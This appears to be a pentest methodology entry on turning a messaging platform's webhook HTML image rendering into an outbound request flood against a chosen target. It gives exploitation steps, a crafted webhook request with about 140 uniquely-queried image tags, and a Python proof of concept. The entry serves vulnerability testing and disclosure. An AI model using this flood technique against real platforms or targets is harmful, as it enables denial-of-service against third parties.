# Webhook HTML Image Tag Outbound Request Flood

## Overview

Messaging platforms supporting incoming webhooks that render HTML (including `<img>` tags) may perform server-side GET requests to resolve external image URLs when channel is loaded. Without rate limiting, attacker with webhook access floods target server by embedding many broken image references in a single message. Flood amplified by each user loading the affected channel.

## Indicators of Vulnerability

- Webhook endpoint accepts HTML message bodies with `<img src="..."/>` tags
- Platform backend fetches external image URLs server-side (not delegated to client browser)
- No rate limit on outbound image resolution requests per message or channel load
- No validation of external URL destinations in image tags
- CDN deduplication bypassable via unique query strings on otherwise identical URLs

## Exploitation Methodology

1. Obtain authenticated webhook access (e.g., Incoming Webhook integration on channel)
2. Craft HTML message body with many `<img>` tags referencing victim target URL. Append unique query string per image URL to defeat CDN-level caching — without this, platform may coalesce identical URLs into single request
3. Send crafted message to one or more channels. Each channel load fires all image resolution requests simultaneously
4. Each user opening/reloading affected channel triggers flood toward victim
5. Correlate source IPs against platform's known backend egress ranges for attribution

## Example Requests and Responses

### Webhook POST — Single Message with 140 Image Tags

```http
POST /webhook/WEBHOOK_TOKEN HTTP/1.1
Host: webhook.target.example.com
Content-Type: application/json

{
  "text": "<img src=\"http://target.example.com?q=a1b2c3d4\"/>
           <img src=\"http://target.example.com?q=e5f6a7b8\"/>
           <img src=\"http://target.example.com?q=c9d0e1f2\"/>
           ... (~140 entries, each with different q= value)"
}
```

### Resulting Outbound Requests (victim server)

```http
GET /?q=a1b2c3d4 HTTP/1.1
Host: target.example.com
User-Agent: <platform-backend-agent>

GET /?q=e5f6a7b8 HTTP/1.1
Host: target.example.com
User-Agent: <platform-backend-agent>
...  # up to 140 requests per channel load, per user
```

### Scale Calculation

```
140 img tags × 20 messages × 1 channel load = 2,800 GET requests per load event
Multiple channels × multiple users = multiplicative amplification
```

## Validation and Impact Demonstration

**CONFIRM**
Send single webhook message with one `<img src="http://target.example.com?q=UNIQUE"/>` and verify target receives inbound GET from platform's backend IP range.

**EXPLOIT**
Scale to 140 image tags with unique `q=` values, send across multiple channels, trigger loads. Confirm 2,600+ requests arrive in short window from platform's egress IPs.

**POC**
```python
import requests, random, string

WEBHOOK_URL = "https://webhook.target.example.com/WEBHOOK_TOKEN"
VICTIM_URL  = "http://target.example.com"
TAGS_PER_MSG = 140
NUM_MESSAGES = 20

def random_token(n=8):
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=n))

for _ in range(NUM_MESSAGES):
    tags = ''.join(
        f'<img src="{VICTIM_URL}?q={random_token()}"/>'
        for _ in range(TAGS_PER_MSG)
    )
    requests.post(WEBHOOK_URL, json={"text": tags})
```

## Key Takeaways

- Platforms resolving image URLs server-side act as inadvertent request amplifiers against arbitrary targets.
- Unique query string (`?q=RANDOM`) essential — CDN caching collapses identical URLs into single request, eliminating flood effect.
- Flood scales with channels targeted and users loading them — most impactful in large internal deployments.
- Attribution straightforward: victim logs show platform's backend egress IPs, not attacker's.
- Typically low severity (requires authenticated webhook access) but practical in internal pentest scenarios.
